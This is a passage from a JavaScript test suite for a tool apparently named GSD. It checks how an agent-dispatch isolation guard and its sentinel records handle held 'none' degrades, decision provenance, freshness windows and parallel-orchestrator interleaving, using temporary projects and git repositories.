    delete childEnv.CLAUDE_ENV_FILE;
    return runHookSeam(script, [], { interpreter: 'bash', cwd: dir, env: childEnv, timeoutMs: HOOK_FANOUT_TIMEOUT_MS });
  }

  // The scope each block records at: the gate is unscoped, the executor site names its phase.
  const SITE_SCOPE = { 'dispatch-isolation-gate.md': null, 'executor-isolation-dispatch.md': '7' };
  const guardModule = require('../hooks/gsd-agent-isolation-guard.js');

  for (const [name, file] of GATE_SOURCES) {
    test(`${name}: a HELD none runs sequentially — no FATAL, and re-records none at the site's own scope`, { skip: NO_BASH }, (t) => {
      const dir = createTempProject('gsd-4904-gate-held-');
      t.after(() => cleanup(dir));
      // Both writes on a pinned clock, a minute apart, so a re-record that did
      // not happen cannot pass as one written in the same millisecond.
      const T0 = 1_000_000_000_000;
      const pinned = (now) => ({ GSD_TEST_MODE: '1', GSD_NOW_MS: String(now) });
      const degrade = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--plan', 'plan-a', '--force-isolation', 'none'], dir,
        isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', ...pinned(T0) } }));
      assert.equal(degrade.success, true, degrade.error);
      assert.equal(readSentinelRaw(dir).written_at, T0, 'precondition: the held degrade was written at T0');
      const run = runResolveBlock(dir, file, `gsd_run() { node ${JSON.stringify(TOOLS)} "$@"; }`, pinned(T0 + 60000));
      assert.equal(run.outcome, 'exited', run.stderr);
      assert.equal(run.exitCode, 0, `the block failed closed on a held none: ${run.stderr}`);
      assert.match(run.stdout, /^ISOLATION=none$/m);
      assert.match(run.stdout, /^USE_WORKTREES=false$/m);
      assert.match(run.stderr, /held at none/);
      assert.doesNotMatch(run.stderr, /FATAL/);
      const sentinel = readSentinelRaw(dir);
      assert.equal(sentinel.isolation, 'none');
      assert.equal(sentinel.decided_by, 'caller', 'the re-record ran: it forces the final value');
      assert.equal(sentinel.plan, null, 'the re-record replaced the held plan-a record with this site\'s scope');
      assert.equal(sentinel.phase, SITE_SCOPE[name]);
      assert.equal(sentinel.written_at, T0 + 60000, 'the re-record is written at this site\'s time, not the held record\'s');
    });

    test(`${name}: re-recording a HELD none keeps its decided_at, so following a hold does not restart it`, { skip: NO_BASH }, (t) => {
      const dir = createTempProject('gsd-4904-gate-renew-');
      t.after(() => cleanup(dir));
      const T0 = 1_000_000_000_000;
      const pinned = (now) => ({ GSD_TEST_MODE: '1', GSD_NOW_MS: String(now) });
      const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--force-isolation', 'none'], dir,
        isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', ...pinned(T0) } }));
      assert.equal(r.success, true, r.error);
      const run = runResolveBlock(dir, file, `gsd_run() { node ${JSON.stringify(TOOLS)} "$@"; }`, pinned(T0 + 60000));
      assert.equal(run.exitCode, 0, run.stderr);
      assert.match(run.stderr, /held at none/);
      // A later tool call restores `_RENEW_HELD` from this line, so both blocks must print it.
      assert.match(run.stderr, new RegExp(`held at none.* _RENEW_HELD=${T0}$`, 'm'),
        'the held warning must end with the value a later tool call restores');
      const sentinel = readSentinelRaw(dir);
      assert.equal(sentinel.written_at, T0 + 60000, 'the site re-recorded');
      assert.equal(sentinel.decided_at, T0, 'and kept the held decision\'s time');
    });

    // With the re-record skipped, the guard read
    // the HELD record at dispatch time — a description that parses as another
    // phase, or the held record lapsing before the dispatch, made it fall back
    // to the registry and deny the sequential dispatch the hold asked for.
    test(`${name}: after following a hold, the guard allows the sequential dispatch it leads to`, { skip: NO_BASH }, (t) => {
      // A git repository: outside one the guard's registry fallback already answers `none`
      // (#4734), and the deny this test guards against could not happen at all.
      const dir = createTempGitProject('gsd-4904-gate-held-guard-');
      t.after(() => cleanup(dir));
      // A GSD project on a harness-worktree host: without config.json the guard is inert.
      fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: true } }));
      const heldWrittenAt = shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);
      const run = runResolveBlock(dir, file, `gsd_run() { node ${JSON.stringify(TOOLS)} "$@"; }`);
      assert.equal(run.exitCode, 0, run.stderr);
      const savedRuntime = process.env.GSD_RUNTIME;
      process.env.GSD_RUNTIME = 'claude';
      t.after(() => { if (savedRuntime === undefined) delete process.env.GSD_RUNTIME; else process.env.GSD_RUNTIME = savedRuntime; });
      const dispatch = (description, nowMs) => guardModule.evaluateDispatch({
        tool_name: 'Agent', cwd: dir,
        tool_input: { subagent_type: 'gsd-executor', description, prompt: 'do the work' },
      }, nowMs === undefined ? {} : { clock: { now: () => nowMs } });
      // A quick task's description is user text; this one parses as phase 7 — the held record's own phase.
      assert.equal(dispatch('Execute: fix the crash when we execute plan 01 of phase 7').action, 'allow');
      if (SITE_SCOPE[name] === null) {
        // Only the unscoped gate leads to dispatches whose identity can name another phase.
        assert.equal(dispatch('Execute: fix the crash when we execute plan 02 of phase 8').action, 'allow',
          'a description naming another phase must not be judged against the held plan-a record');
      }
      assert.equal(dispatch('Execute: a quick task', heldWrittenAt + SENTINEL_STALE_MS + 1).action, 'allow',
        'the dispatch must not lapse with the HELD record\'s ten minutes');
    });

    // The pick prints `held:` with nothing after it unless `decidedAt` is a
    // non-negative safe integer. The block then follows the hold with an empty
    // `_RENEW_HELD`, so its re-record is a fresh decision. That restarts the ten
    // minutes, so the degrade can last longer than a renewal would keep it, never
    // shorter: the safe direction, since the held answer is sequential dispatch.
    test(`${name}: a HELD none with no usable decidedAt runs sequentially and re-records it as a fresh decision`, { skip: NO_BASH }, (t) => {
      for (const decidedAt of [undefined, null, '1000000000000', -1, 1.5]) {
        const label = `decidedAt=${JSON.stringify(decidedAt)}`;
        const dir = createTempProject('gsd-4904-gate-held-nodate-');
        t.after(() => cleanup(dir));
        const answer = JSON.stringify({ runtime: 'claude', isolation: 'none', exec: null, harnessFlag: null, held: true, decidedAt });
        const log = path.join(dir, 'gsd-run.log');
        const run = runResolveBlock(dir, file,
          `gsd_run() { case "$*" in *"--json"*) printf '%s' '${answer}' ;; *) printf '%s\\n' "$*" >> ${JSON.stringify(log)} ;; esac; }`);
        assert.equal(run.outcome, 'exited', `${label}: ${run.stderr}`);
        assert.equal(run.exitCode, 0, `${label}: the block failed closed on a held none: ${run.stderr}`);
        assert.match(run.stdout, /^ISOLATION=none$/m, label);
        assert.match(run.stdout, /^USE_WORKTREES=false$/m, label);
        assert.match(run.stderr, /held at none.* _RENEW_HELD=$/m, `${label}: the warning prints an empty value`);
        const calls = splitLines(fs.readFileSync(log, 'utf8')).filter(Boolean);
        const reRecord = calls.filter((c) => c.includes('--force-isolation none'));
        assert.equal(reRecord.length, 1, `${label}: expected one re-record, got ${JSON.stringify(calls)}`);
        assert.doesNotMatch(reRecord[0], /--renew-held/, `${label}: with no decision time the re-record must not claim a renewal`);
      }
    });

    test(`${name}: a none that is NOT held is a host with no primitive — still FATAL`, { skip: NO_BASH }, (t) => {
      const dir = createTempProject('gsd-4904-gate-declared-');
      t.after(() => cleanup(dir));
      const answer = JSON.stringify({ runtime: 'claude', isolation: 'none', exec: null, harnessFlag: null, held: false });
      const run = runResolveBlock(dir, file, `gsd_run() { case "$*" in *"--json"*) printf '%s' '${answer}' ;; *) return 0 ;; esac; }`);
      assert.equal(run.outcome, 'exited', run.stderr);
      assert.equal(run.exitCode, 1);
      assert.match(run.stderr, /declares no executor-isolation primitive/);
      assert.doesNotMatch(run.stderr, /held at none/);
    });
  }

  // After a held phase-level answer the per-plan
  // gate inherits USE_WORKTREES=false and forces a literal `none` for each
  // plan. Without the held answer's time that write restarted the hold.
  function perPlanReRecordBlock() {
    const perPlan = path.join(__dirname, '..', 'gsd-core', 'workflows', 'execute-phase', 'steps', 'per-plan-worktree-gate.md');
    const lines = splitLines(fs.readFileSync(perPlan, 'utf8'));
    const marker = lines.findIndex((l) => l.includes('if [ "${USE_WORKTREES_FOR_PLAN:-}" = "false" ]; then'));
    assert.notEqual(marker, -1, 'the per-plan re-record block is where this test expects it');
    let open = marker; while (open > 0 && lines[open].trim() !== '```bash') open--;
    let close = marker; while (close < lines.length && lines[close].trim() !== '```') close++;
    return lines.slice(open + 1, close).join('\n');
  }

  test('per-plan-worktree-gate.md after a held answer: the plan-scoped record keeps the held decision time', { skip: NO_BASH }, (t) => {
    const dir = createTempProject('gsd-4904-perplan-renew-');
    t.after(() => cleanup(dir));
    const T0 = 1_000_000_000_000;
    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--force-isolation', 'none'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_TEST_MODE: '1', GSD_NOW_MS: String(T0) } }));
    assert.equal(r.success, true, r.error);
    const perPlanBlock = perPlanReRecordBlock();
    const script = path.join(dir, 'per-plan.sh');
    fs.writeFileSync(script, [
      'set -u',
      `gsd_run() { node ${JSON.stringify(TOOLS)} "$@"; }`,
      'USE_WORKTREES=true; RUNTIME=claude; PHASE_NUMBER=7',
      resolveIsolationBlock(GATE_SOURCES[1][1]),
      'plan_id=plan-a; USE_WORKTREES_FOR_PLAN="$USE_WORKTREES"',
      perPlanBlock,
      'printf "USE_WORKTREES_FOR_PLAN=%s\\n" "$USE_WORKTREES_FOR_PLAN"',
    ].join('\n'));
    const childEnv = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WS: '', GSD_TEST_MODE: '1', GSD_NOW_MS: String(T0 + 60000) } });
    delete childEnv.CLAUDE_ENV_FILE;
    const run = runHookSeam(script, [], { interpreter: 'bash', cwd: dir, env: childEnv, timeoutMs: HOOK_FANOUT_TIMEOUT_MS });
    assert.equal(run.exitCode, 0, run.stderr);
    assert.match(run.stdout, /^USE_WORKTREES_FOR_PLAN=false$/m);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.plan, 'plan-a', 'the per-plan gate wrote the last record');
    assert.equal(sentinel.written_at, T0 + 60000);
    assert.equal(sentinel.decided_at, T0, 'and it kept the held phase decision\'s time');
  });

  // Execute-phase resolves at step 2.5 and runs Part 2 at step 3, in a later
  // tool call whose shell no longer holds `_RENEW_HELD`. The orchestrator
  // restores it from the held warning; with nothing printed, Part 2 recorded
  // a fresh decision and restarted the ten minutes on every plan.
  test('executor-isolation-dispatch.md -> per-plan Part 2 in a new shell: the value restored from the held warning keeps the decision time', { skip: NO_BASH }, (t) => {
    const dir = createTempProject('gsd-4904-perplan-restore-');
    t.after(() => cleanup(dir));
    const T0 = 1_000_000_000_000;
    const pinned = (now) => ({ GSD_TEST_MODE: '1', GSD_NOW_MS: String(now) });
    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--force-isolation', 'none'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', ...pinned(T0) } }));
    assert.equal(r.success, true, r.error);
    const gsdRun = `gsd_run() { node ${JSON.stringify(TOOLS)} "$@"; }`;
    const resolve = runResolveBlock(dir, GATE_SOURCES[1][1], gsdRun, pinned(T0 + 60000));
    assert.equal(resolve.exitCode, 0, resolve.stderr);
    const printed = /held at none.* _RENEW_HELD=(\S*)$/m.exec(resolve.stderr);
    assert.ok(printed, `the held warning printed no _RENEW_HELD for the next tool call to restore: ${resolve.stderr}`);
    assert.equal(printed[1], String(T0));

    const script = path.join(dir, 'per-plan-restored.sh');
    fs.writeFileSync(script, [
      'set -u',
      gsdRun,
      `PHASE_NUMBER=7; plan_id=plan-a; USE_WORKTREES_FOR_PLAN=false; _RENEW_HELD=${JSON.stringify(printed[1])}`,
      perPlanReRecordBlock(),
    ].join('\n'));
    const childEnv = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WS: '', ...pinned(T0 + 120000) } });
    delete childEnv.CLAUDE_ENV_FILE;
    const run = runHookSeam(script, [], { interpreter: 'bash', cwd: dir, env: childEnv, timeoutMs: HOOK_FANOUT_TIMEOUT_MS });
    assert.equal(run.exitCode, 0, run.stderr);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.plan, 'plan-a', 'Part 2 wrote the last record');
    assert.equal(sentinel.written_at, T0 + 120000);
    assert.equal(sentinel.decided_at, T0, 'the restored value kept the held decision time, so the hold did not restart');
  });

  for (const [name, file] of GATE_SOURCES) test(`${name}: with no record the block resolves the live capability and records it`, { skip: NO_BASH }, (t) => {
    const dir = createTempProject('gsd-4904-gate-live-');
    t.after(() => cleanup(dir));
    // The executor block also runs the #683 base-check and the orphan reaper, which need a
    // git fork base this fixture does not have; stub those two verbs, keep every isolation call real.
    const run = runResolveBlock(dir, file, `gsd_run() { case "$2" in worktree.base-check) echo false ;; worktree.reap-orphans) : ;; *) node ${JSON.stringify(TOOLS)} "$@" ;; esac; }`);
    assert.equal(run.outcome, 'exited', run.stderr);
    assert.equal(run.exitCode, 0, run.stderr);
    assert.match(run.stdout, /^ISOLATION=harness-worktree$/m);
    assert.match(run.stdout, /^USE_WORKTREES=true$/m);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.equal(sentinel.decided_by, 'caller', 'the re-record ran: it forces the final value');
    assert.equal(sentinel.phase, SITE_SCOPE[name]);
  });

  // An answer outside the vocabulary is no verdict, held or not — including one carrying a
  // byte bash drops from a command substitution, which would otherwise arrive as a valid value.
  for (const answer of [
    '{"isolation":"harness-\\u0000worktree","held":false}',
    '{"isolation":"garbage","held":true}',
  ]) test(`both blocks treat an out-of-vocabulary answer as unresolved: ${answer}`, { skip: NO_BASH }, (t) => {
    for (const [name, file] of GATE_SOURCES) {
      const dir = createTempProject('gsd-4904-gate-vocab-');
      t.after(() => cleanup(dir));
      const run = runResolveBlock(dir, file, `gsd_run() { case "$*" in *"--json"*) printf '%s' '${answer}' ;; *) return 0 ;; esac; }`);
      assert.equal(run.exitCode, 1, `${name}: ${run.stdout}`);
      assert.match(run.stderr, /could not resolve this runtime's executor-isolation capability/, name);
      assert.doesNotMatch(run.stderr, /held at none/, name);
    }
  });
});

// ─── #4630 ADR Phase 2 — one vocabulary owner, and a recorded decision that
// says who made it ───────────────────────────────────────────────────────────
//
// Carried from closed PRs #4620 (#4561, the vocabulary owner + the hold) and
// #4232 (#4222, the in-resolver base-check re-derivation). Folded together the
// two contradict: the degrade #4222 re-derives is written as a fresh, in-scope
// `none`, which is exactly the shape #4561's hold protects — so the next plain
// query held the resolver's OWN previous answer and "#4222 reads live git
// state" quietly stopped being true. The record now states WHO decided, and
// the hold keys on that instead of on value-plus-freshness.
describe('#4630 — the isolation record states who decided it, so a re-query knows what it may re-derive', () => {
  function git(args, cwd) {
    return gitOrThrow(args, { cwd });
  }
  const env = (dir) => isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } });

  function writeClaudeConfig(dir) {
    fs.writeFileSync(
      path.join(dir, '.planning', 'config.json'),
      JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: true } }),
    );
  }

  function divergedProject(t, prefix) {
    const dir = createTempGitProject(prefix);
    const bare = fs.mkdtempSync(path.join(os.tmpdir(), `${prefix}origin-`));
    t.after(() => { cleanup(dir); cleanup(bare); });
    git(['init', '--bare'], bare);
    git(['remote', 'add', 'origin', bare], dir);
    const branch = git(['rev-parse', '--abbrev-ref', 'HEAD'], dir).trim();
    git(['push', '-u', 'origin', branch], dir);
    git(['symbolic-ref', 'refs/remotes/origin/HEAD', `refs/remotes/origin/${branch}`], dir);
    writeClaudeConfig(dir);
    fs.appendFileSync(path.join(dir, 'README.md'), 'local divergence\n');
    git(['add', '-A'], dir);
    git(['-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-m', 'diverge'], dir);
    return dir;
  }

  test('a degrade the RESOLVER re-derived is recorded as `resolver` — the provenance that lets a later query re-evaluate it', (t) => {
    const dir = divergedProject(t, 'gsd-4630-prov-resolver-');
    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const rec = readSentinelRaw(dir);
    assert.equal(rec.isolation, 'none', 'precondition: the diverged repo degraded');
    assert.equal(rec.decided_by, 'resolver', 'the resolver derived this from live git state');
  });

  test('a FORCED degrade is recorded as `caller` and a plain re-query holds it — #4561 unchanged', (t) => {
    const dir = createTempProject('gsd-4630-prov-caller-');
    t.after(() => cleanup(dir));
    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '7', '--force-isolation', 'none'],
      dir, env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    assert.equal(readSentinelRaw(dir).decided_by, 'caller', 'a force is the caller\'s decision, not a re-derivation');

    const written = readSentinelRaw(dir).written_at;
    const requery = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'the caller\'s degrade is held');
    assert.equal(readSentinelRaw(dir).written_at, written, 'held means NOT rewritten');
  });

  test('record-dispatch-isolation stamps `caller`, like a --force-isolation record', (t) => {
    const dir = createTempProject('gsd-4630-prov-recordverb-');
    t.after(() => cleanup(dir));
    const r = runGsdTools(
      ['record-dispatch-isolation', '--isolation', 'none', '--phase', '7', '--plan', 'plan-a'],
      dir, env(dir),
    );
    assert.equal(r.success, true, r.error);
    assert.equal(readSentinelRaw(dir).decided_by, 'caller');
  });

  test('a record with NO provenance (written by a pre-#4630 gsd-tools) is HELD, not clobbered — the default is the safe direction', (t) => {
    const dir = createTempProject('gsd-4630-prov-legacy-');
    t.after(() => cleanup(dir));
    // writeSentinel emits exactly the pre-#4630 shape: no decided_by at all.
    //
    // NEGATIVE CONTROL: also GREEN pre-fix, where every fresh in-scope `none`
    // was held unconditionally — so it does not discriminate this change. It
    // is kept as a FORWARD guard: it reds if the unknown-provenance default is
    // ever flipped to `resolver`, which would silently reopen #4222's failure
    // (the guard refusing a dispatch the degrade mandated) for every record
    // written by an older gsd-tools still in flight during an upgrade.
    writeSentinel(dir, { isolation: 'none', phase: '7', plan: 'plan-a' });
    const raw = readSentinelRaw(dir);
    assert.equal('decided_by' in raw, false, 'precondition: the fixture really is fieldless');

    const requery = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none',
      'an unknown provenance reads as the caller\'s: holding costs a sequential run, clobbering makes the guard refuse the dispatch');
  });

  test('#4734 stays the guard\'s: a non-git root records the capability, and the resolver re-derives no base-check degrade there', (t) => {
    // A non-git root has no HEAD to compare against a fork base, so the base
    // check has derived nothing. #4734's own guard fallback already allows the
    // flag-less dispatch; recording `none` here would make the resolver a
    // second owner of that decision.
    const dir = createTempProject('gsd-4630-nogit-');
    t.after(() => cleanup(dir));
    writeClaudeConfig(dir);
    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree',
      'the resolver records the host capability; the non-git degrade belongs to the guard');
  });

  test('a force the resolver OVERRULES is recorded as `resolver` — the caller asked for harness-worktree, so the base-check `none` is not the caller\'s to hold', (t) => {
    // The #4222 degrade is applied AFTER --force-isolation (it wins over a
    // force, mirroring #3737), so a caller forcing `harness-worktree` on a
    // diverged repo gets `none` recorded. Stamping that `caller` because a
    // force was APPLIED would let a later plain query hold a degrade the
    // resolver itself derived, and #4222's "not sticky" would fail on this
    // path. Provenance names who produced the recorded VALUE: it is the
    // caller's only when it is what the caller forced.
    const dir = divergedProject(t, 'gsd-4630-overrule-');
    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'harness-worktree'],
      dir, env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    const rec = readSentinelRaw(dir);
    assert.equal(rec.isolation, 'none', 'precondition: the base-check degrade wins over the force');
    assert.equal(rec.decided_by, 'resolver', 'the caller asked for harness-worktree; the `none` is the resolver\'s');

    const branch = git(['rev-parse', '--abbrev-ref', 'HEAD'], dir).trim();
    git(['push', 'origin', branch], dir);
    const plain = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(plain.success, true, plain.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree',
      'once HEAD catches up, the resolver re-evaluates a degrade it derived itself');
  });

  test('a caller `none` recorded while the base check ALSO degrades keeps its provenance — the resolver\'s concurrent `none` does not overwrite it', (t) => {
    // The overlap: a producer the resolver cannot reach (per-plan submodule
    // gate, Pattern B, the single-agent fallback) forces `none` on a repo
    // that is ALSO diverged. A plain query then derives `none` itself. If it
    // writes that `none` as `resolver`, the caller's decision is silently
    // re-owned, and when HEAD catches up the next plain query records
    // harness-worktree: #4561's clobber, reintroduced on exactly the repos
    // where both degrades apply. The hold must be consulted on every plain
    // query, not only when the resolver would write something other than none.
    const dir = divergedProject(t, 'gsd-4630-overlap-');
    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'none'],
      dir, env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    assert.equal(readSentinelRaw(dir).decided_by, 'caller', 'precondition: the forced none is the caller\'s');

    const plainWhileDiverged = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(plainWhileDiverged.success, true, plainWhileDiverged.error);
    assert.equal(readSentinelRaw(dir).decided_by, 'caller',
      'a plain query that re-derives none itself must not re-own the caller\'s record');

    const branch = git(['rev-parse', '--abbrev-ref', 'HEAD'], dir).trim();
    git(['push', 'origin', branch], dir);
    const plainAfterCatchUp = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(plainAfterCatchUp.success, true, plainAfterCatchUp.error);
    const rec = readSentinelRaw(dir);
    assert.equal(rec.isolation, 'none', 'the caller\'s degrade outlives the divergence: the resolver never owned it');
    assert.equal(rec.decided_by, 'caller');
  });
});

describe('#4561/#4630 — the hold\'s freshness window at both boundaries (readSentinelAt, injected clock)', () => {
  // heldDegradeRecord (gsd-tools.cjs) holds a record only when readSentinelAt
  // reports it fresh — its own gate is `held.stale`, passed straight through —
  // so the window's boundaries live in the reader. The reader's clock is
  // injectable (RULESET.TESTS.clock-seam), and
  // these rows drive it at limit-1 / limit / limit+1 on both bounds
  // (RULESET.TESTS.boundary-coverage): the staleness bound `age >=
  // SENTINEL_STALE_MS` and the future-skew bound `age < -5000`.
  const { readSentinelAt } = require('../hooks/lib/isolation-sentinel.js');
  const WRITTEN_AT = 1_000_000_000_000;
  const atAge = (age) => ({ now: () => WRITTEN_AT + age });
  const ROWS = [
    { age: SENTINEL_STALE_MS - 1, stale: false },
    { age: SENTINEL_STALE_MS, stale: true },
    { age: SENTINEL_STALE_MS + 1, stale: true },
    { age: -4999, stale: false },
    { age: -5000, stale: false },
    { age: -5001, stale: true },
  ];
  // The three provenance shapes a hold can meet: a pre-#4630 record with no
  // field (reads as caller), and each explicit producer.
  const PROVENANCE = [
    { decided_by: undefined, decidedBy: 'caller' },
    { decided_by: 'caller', decidedBy: 'caller' },
    { decided_by: 'resolver', decidedBy: 'resolver' },
  ];

  let dir;
  before(() => { dir = createTempProject('gsd-4630-window-'); });
  after(() => cleanup(dir));

  function writeRecord(decidedBy) {
    const rec = { isolation: 'none', harness_flag: null, phase: '7', plan: null, written_at: WRITTEN_AT };
    if (decidedBy !== undefined) rec.decided_by = decidedBy;
    fs.mkdirSync(path.dirname(sentinelFile(dir)), { recursive: true });
    fs.writeFileSync(sentinelFile(dir), JSON.stringify(rec));
  }

  for (const { decided_by, decidedBy } of PROVENANCE) {
    for (const { age, stale } of ROWS) {
      test(`decided_by=${decided_by ?? '(absent)'}, age ${age} ms -> ${stale ? 'STALE (never held)' : 'fresh (holdable)'}`, () => {
        writeRecord(decided_by);
        const held = readSentinelAt(dir, { clock: atAge(age) });
        assert.equal(held.present, true);
        assert.equal(held.malformed, false);
        assert.equal(held.stale, stale);
        // The fields the hold gates on after freshness ride through unchanged
        // at every boundary, so a fresh row is held exactly when it is the
        // caller's.
        assert.equal(held.isolation, 'none');
        assert.equal(held.decidedBy, decidedBy);
        assert.equal(held.phase, '7');
        assert.equal(held.writtenAt, WRITTEN_AT);
      });
    }
  }
});

// #4904: every gate that follows a held
// `none` re-records it, so the guard has a fresh record at its own dispatch.
// That re-record used to restart the hold as well, so runs started less than
// ten minutes apart kept a degrade alive indefinitely and a base-check degrade
// outlived HEAD catching up. The record now carries `decided_at`; a
// `--renew-held` re-record keeps it, and the hold lapses ten minutes after it.
// #5682 gave each dispatch its own keyed record because a parallel orchestrator's
// write replaces the single legacy slot. The hold has to read those records too:
// a query that still read only the legacy slot would miss its own `none`, record
// the host's capability, and overwrite that keyed record, which is the #4561 race
// on the records #5682 added to keep. Every row drives the real CLI on a pinned
// clock (GSD_NOW_MS) and reads the files it wrote.
describe('#5682/#4904: the hold reads the record at the query\'s own scope, so a parallel orchestrator cannot clobber it', () => {
  const A = { phase: '21', plan: '21-13' };
  const B = { phase: '23', plan: '23-15' };
  const T0 = 1_000_000_000_000;
  const env = (dir, now) => isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_TEST_MODE: '1', GSD_NOW_MS: String(now) } });
  const scope = ({ phase, plan } = {}) => [...(phase ? ['--phase', phase] : []), ...(plan ? ['--plan', plan] : [])];
  const query = (dir, now, args) => {
    const r = runGsdTools(['query', 'dispatch-isolation', ...args], dir, env(dir, now));
    assert.equal(r.success, true, r.error);
    return r;
  };
  const force = (dir, now, mode, s, extra = []) => query(dir, now, ['--raw', ...scope(s), '--force-isolation', mode, ...extra]);
  const plain = (dir, now, s) => JSON.parse(query(dir, now, ['--json', ...scope(s)]).output);
  const keyedFile = (dir, name) => path.join(dir, '.gsd', 'dispatch-isolation', `${name}.json`);
  const readKeyed = (dir, name) => JSON.parse(fs.readFileSync(keyedFile(dir, name), 'utf8'));
  const project = (t) => {
    const dir = createTempProject('gsd-5682-hold-');
    t.after(() => cleanup(dir));
    return dir;
  };

  test('A/B interleaving at plan scope: B\'s forced write does not end A\'s hold, and A\'s keyed none survives A\'s plain query', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', B);
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 2000, A);

    assert.equal(answer.held, true, 'A is held though the legacy slot now carries B');
    assert.equal(answer.isolation, 'none');
    assert.equal(answer.decidedAt, T0);
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA, 'A\'s keyed record is not rewritten');
    assert.equal(readSentinelRaw(dir).phase, B.phase, 'a held query writes nothing, so the legacy slot stays B\'s');
    const guardReads = readSentinel(dir, { clock: { now: () => T0 + 2000 }, dispatchIds: A });
    assert.equal(guardReads.isolation, 'none', 'the record the guard reads for A still says sequential');
  });

  test('A/B interleaving at phase scope: the phase-level keyed record is held the same way', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', { phase: A.phase });
    force(dir, T0 + 1000, 'harness-worktree', { phase: B.phase });
    const recordOfA = readKeyed(dir, A.phase);

    const answer = plain(dir, T0 + 2000, { phase: A.phase });

    assert.equal(answer.held, true);
    assert.deepEqual(readKeyed(dir, A.phase), recordOfA);
  });

  test('a phase query holds a plan-scoped degrade the legacy slot lost, so "a same-phase re-query holds it" stays true under interleaving', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', B);

    const answer = plain(dir, T0 + 2000, { phase: A.phase });

    assert.equal(answer.held, true);
    assert.equal(fs.existsSync(keyedFile(dir, A.phase)), false, 'a held query records no phase-level capability over the plan\'s degrade');
  });

  test('a NEWER unscoped write cannot outrank the query\'s own keyed record: it applies to every dispatch, but it is not at this scope', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', {});
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 2000, A);

    assert.equal(answer.held, true);
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA);
  });

  // The two below decide through the real guard: a reader-level read could not tell a
  // blocked dispatch from one the hook stopped blocking.
  const guardProject = (t) => {
    // Not a git project: in a fresh one, with no fork base to resolve, #4232's base check
    // degrades the unscoped forced write to `none`.
    const dir = project(t);
    fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: true } }));
    const savedRuntime = process.env.GSD_RUNTIME;
    process.env.GSD_RUNTIME = 'claude';
    t.after(() => { if (savedRuntime === undefined) delete process.env.GSD_RUNTIME; else process.env.GSD_RUNTIME = savedRuntime; });
    return dir;
  };
  const dispatch = (dir, now, extra = {}) => require('../hooks/gsd-agent-isolation-guard.js').evaluateDispatch({
    tool_name: 'Agent', cwd: dir,
    tool_input: { subagent_type: 'gsd-executor', prompt: `[gsd:dispatch phase="${A.phase}" plan="${A.plan}"] do the work`, ...extra },
  }, { clock: { now: () => now } });

  test('a newer unscoped write makes the guard demand the flag of a held plan, and only the sequential gate\'s forced re-record hands the plan back', (t) => {
    const dir = guardProject(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', {});

    const answer = plain(dir, T0 + 2000, A);

    assert.equal(answer.held, true, 'the query reads by scope');
    assert.equal(dispatch(dir, T0 + 2000).reasonCode, 'harness_flag_missing', 'the guard reads by recency');
    assert.equal(dispatch(dir, T0 + 2000, { isolation: 'worktree' }).action, 'allow', 'a plan stored as `true` dispatches with the flag');
